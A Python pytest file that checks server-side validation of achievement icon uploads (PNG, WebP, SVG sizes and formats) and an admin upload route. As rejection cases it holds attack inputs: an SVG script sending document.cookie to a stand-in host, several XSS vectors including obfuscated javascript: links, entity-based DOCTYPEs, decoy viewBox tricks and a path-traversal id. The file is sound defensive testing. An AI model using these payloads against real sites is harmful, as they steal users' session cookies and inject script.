"""Achievement icon upload — server-side format and dimension validation."""
import base64
import struct
import zlib

import pytest
from fastapi import HTTPException


def _png(width: int, height: int) -> bytes:
    """A minimal but structurally valid PNG with the given dimensions."""
    def chunk(tag: bytes, data: bytes) -> bytes:
        return (struct.pack(">I", len(data)) + tag + data
                + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF))
    ihdr = struct.pack(">IIBBBBB", width, height, 8, 6, 0, 0, 0)
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IEND", b"")


def _webp(width: int, height: int, variant: str) -> bytes:
    """A minimal but structurally valid WebP container for the given variant.

    Builds real RIFF/WEBP container bytes (not a mock) so the test pins the
    actual byte offsets `_webp_dimensions` reads, per variant:
      - VP8X: 24-bit LE width-1/height-1 at chunk-data offset 4..10
      - "VP8 ": 14-bit width/height at chunk-data offset 6..10
      - VP8L: packed 14-bit width-1/height-1 in a uint32 at chunk-data offset 1..5
    """
    if variant == "VP8X":
        payload = (
            b"\x00" + b"\x00\x00\x00"
            + (width - 1).to_bytes(3, "little")
            + (height - 1).to_bytes(3, "little")
        )
        fourcc = b"VP8X"
    elif variant == "VP8 ":
        payload = (
            b"\x00\x00\x00" + b"\x9d\x01\x2a"
            + struct.pack("<H", width & 0x3FFF)
            + struct.pack("<H", height & 0x3FFF)
        )
        fourcc = b"VP8 "
    elif variant == "VP8L":
        bits = ((width - 1) & 0x3FFF) | (((height - 1) & 0x3FFF) << 14)
        payload = b"\x2f" + struct.pack("<I", bits) + b"\x00" * 5
        fourcc = b"VP8L"
    else:
        raise ValueError(variant)
    chunk = fourcc + struct.pack("<I", len(payload)) + payload
    riff_size = 4 + len(chunk)  # "WEBP" + chunk
    return b"RIFF" + struct.pack("<I", riff_size) + b"WEBP" + chunk


SQUARE_SVG = b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64"></svg>'
TALL_SVG = b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 128"></svg>'

# A square viewBox planted in a comment ahead of the real (non-square) root
# <svg> element. A naive "search the whole document for viewBox=" parser
# picks up the decoy; only reading the root element's own attributes rejects it.
COMMENT_DECOY_SVG = b'<!-- viewBox="0 0 1 1" --><svg viewBox="0 0 999 100"></svg>'

# A square viewBox on a nested <symbol> (no viewBox on the actual root <svg>).
# Same bypass shape: the decoy appears first in the raw text, ahead of/instead
# of the root element's real (missing) viewBox.
NESTED_DECOY_SVG = (
    b'<svg xmlns="http://www.w3.org/2000/svg">'
    b'<symbol viewBox="0 0 1 1"></symbol>'
    b'<svg viewBox="0 0 999 100"></svg>'
    b'</svg>'
)


class TestValidateIcon:
    def test_accepts_a_512_square_png(self):
        from services.storage_service import validate_icon
        validate_icon(_png(512, 512), "image/png")

    def test_rejects_the_wrong_dimensions(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException) as exc:
            validate_icon(_png(256, 256), "image/png")
        assert exc.value.status_code == 400
        assert "512" in exc.value.detail

    def test_rejects_a_non_square_png(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException):
            validate_icon(_png(512, 256), "image/png")

    def test_rejects_an_unsupported_content_type(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException) as exc:
            validate_icon(_png(512, 512), "image/gif")
        assert exc.value.status_code == 400

    def test_rejects_an_oversized_file(self):
        from services.storage_service import validate_icon
        payload = _png(512, 512) + b"\x00" * (512 * 1024)
        with pytest.raises(HTTPException) as exc:
            validate_icon(payload, "image/png")
        assert "512 KB" in exc.value.detail

    def test_accepts_a_square_svg(self):
        from services.storage_service import validate_icon
        validate_icon(SQUARE_SVG, "image/svg+xml")

    def test_rejects_a_non_square_svg(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException):
            validate_icon(TALL_SVG, "image/svg+xml")

    def test_rejects_an_svg_with_no_viewbox(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException):
            validate_icon(b"<svg></svg>", "image/svg+xml")

    @pytest.mark.parametrize("inner", [
        b"<script>fetch('https://x.example/?c='+document.cookie)</script>",
        b"<SCRIPT >alert(1)</SCRIPT>",
        b'<rect width="64" height="64" onload="alert(1)"/>',
        b'<foreignObject width="64" height="64"><body xmlns="http://www.w3.org/1999/xhtml">'
        b'<img src="x" onerror="alert(1)"/></body></foreignObject>',
        b'<a href="javascript:alert(1)"><rect width="64" height="64"/></a>',
        b'<a href="&#x6A;avascript:alert(1)"><rect width="64" height="64"/></a>',
        b'<use xlink:href="https://x.example/sprite.svg#i"/>',
        b'<image href="https://x.example/track.png" width="64" height="64"/>',
        b'<set attributeName="onmouseover" to="alert(1)"/>',
        b'<a><animate attributeName="href" values="javascript:alert(1)"/></a>',
        b'<a><animate attributeName="xlink:href" values="https://x.example"/></a>',
    ])
    def test_rejects_an_svg_that_can_run_or_fetch_something(self, inner):
        """Icons are public objects served as image/svg+xml: opened directly,
        the file is a document and its script runs (P6-U3)."""
        from services.storage_service import validate_icon
        svg = b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">' + inner + b"</svg>"
        with pytest.raises(HTTPException) as exc:
            validate_icon(svg, "image/svg+xml")
        assert exc.value.status_code == 400

    def test_rejects_an_svg_with_a_doctype_or_entity(self):
        from services.storage_service import validate_icon
        svg = (b'<!DOCTYPE svg [<!ENTITY a "x">]>'
               b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64"></svg>')
        with pytest.raises(HTTPException):
            validate_icon(svg, "image/svg+xml")

    def test_accepts_the_doctype_and_dash_illustrator_writes(self):
        """Code review of #980: the standard SVG 1.1 DOCTYPE (no internal
        subset) and a non-ASCII character reference are what design tools
        emit, and neither can carry script."""
        from services.storage_service import validate_icon
        svg = (b'<?xml version="1.0" encoding="utf-8"?>'
               b'<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" '
               b'"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">'
               b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">'
               b'<title>Streak &#x2014; 7 days</title><rect width="64" height="64"/></svg>')
        validate_icon(svg, "image/svg+xml")

    @pytest.mark.parametrize("svg", [
        # the standard DOCTYPE, but carrying an internal subset
        b'<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" '
        b'"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [<!ENTITY a "x">]>'
        b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64"></svg>',
        # a decimal reference to an ASCII letter
        b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">'
        b'<a href="jav&#97;script:alert(1)"><rect width="64" height="64"/></a></svg>',
        # a reference with no semicolon
        b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64"><title>&#8212</title></svg>',
    ])
    def test_still_refuses_the_forms_that_can_carry_script(self, svg):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException):
            validate_icon(svg, "image/svg+xml")

    def test_accepts_an_ordinary_designed_svg(self):
        """What a design tool exports: namespaces, internal references, a
        gradient, a style block, an inline raster."""
        from services.storage_service import validate_icon
        svg = (b'<?xml version="1.0" encoding="UTF-8"?>'
               b'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" '
               b'viewBox="0 0 64 64"><defs><linearGradient id="g"><stop offset="0" stop-color="#fff"/>'
               b'</linearGradient><path id="p" d="M0 0h64v64H0z"/></defs>'
               b'<style>.a{fill:url(#g)}</style><use xlink:href="#p" class="a"/>'
               b'<image href="data:image/png;base64,iVBORw0KGgo=" width="8" height="8"/>'
               b'<text font-family="Pokemon">Ontario=1</text></svg>')
        validate_icon(svg, "image/svg+xml")

    def test_rejects_a_truncated_png(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException):
            validate_icon(b"\x89PNG\r\n\x1a\n", "image/png")

    def test_rejects_an_svg_with_a_comment_decoy_viewbox(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException):
            validate_icon(COMMENT_DECOY_SVG, "image/svg+xml")

    def test_rejects_an_svg_with_a_nested_element_decoy_viewbox(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException):
            validate_icon(NESTED_DECOY_SVG, "image/svg+xml")

    @pytest.mark.parametrize("variant", ["VP8X", "VP8 ", "VP8L"])
    def test_accepts_a_512_square_webp(self, variant):
        from services.storage_service import validate_icon
        validate_icon(_webp(512, 512, variant), "image/webp")

    def test_rejects_the_wrong_webp_dimensions(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException) as exc:
            validate_icon(_webp(256, 256, "VP8X"), "image/webp")
        assert exc.value.status_code == 400
        assert "512" in exc.value.detail

    def test_rejects_a_truncated_webp(self):
        from services.storage_service import validate_icon
        with pytest.raises(HTTPException):
            validate_icon(_webp(512, 512, "VP8X")[:20], "image/webp")


ACH_ID = "00000000-0000-4000-8000-0000000000a1"  # AUD-P5-04: ids are UUIDs


class TestUploadRoute:
    def test_stores_the_icon_and_patches_the_row(self):
        from unittest.mock import patch
        from fastapi.testclient import TestClient
        from main import app
        from tests.split_patches import patch_admin

        client = TestClient(app)
        payload = base64.b64encode(_png(512, 512)).decode()
        with patch("routes.admin.require_admin"), \
             patch("routes.admin.get_session_user_id", return_value="admin1"), \
             patch_admin("upload_achievement_icon",
                   return_value="https://cdn/icons/a1.png") as up, \
             patch_admin("table") as t, \
             patch_admin("log_admin_action"):
            t.return_value.select.return_value = [{"id": ACH_ID}]
            t.return_value.update.return_value = []
            r = client.post(f"/api/admin/achievements/{ACH_ID}/icon",
                            json={"file_base64": payload, "content_type": "image/png"})
        assert r.status_code == 200
        assert r.json()["icon_url"] == "https://cdn/icons/a1.png"
        up.assert_called_once()

    @pytest.mark.parametrize("achievement_id,rows", [
        ("not-an-achievement", [{"id": ACH_ID}]),
        ("..%2F..%2Fother-bucket%2Fx", [{"id": ACH_ID}]),
        (ACH_ID, []),
    ], ids=["free-text", "path-ish", "no-such-row"])
    def test_an_icon_for_no_achievement_is_a_404_and_stores_nothing(self, achievement_id, rows):
        """AUD-P5-04: the id names a public Storage object, so it is a UUID
        that names a real row before any byte is written."""
        from unittest.mock import patch
        from fastapi.testclient import TestClient
        from main import app
        from tests.split_patches import patch_admin

        payload = base64.b64encode(_png(512, 512)).decode()
        with patch("routes.admin.require_admin"), \
             patch("routes.admin.get_session_user_id", return_value="admin1"), \
             patch_admin("upload_achievement_icon") as up, \
             patch_admin("table") as t, \
             patch_admin("log_admin_action"):
            t.return_value.select.return_value = rows
            r = TestClient(app).post(f"/api/admin/achievements/{achievement_id}/icon",
                                     json={"file_base64": payload, "content_type": "image/png"})
        assert r.status_code == 404
        up.assert_not_called()
        t.return_value.update.assert_not_called()
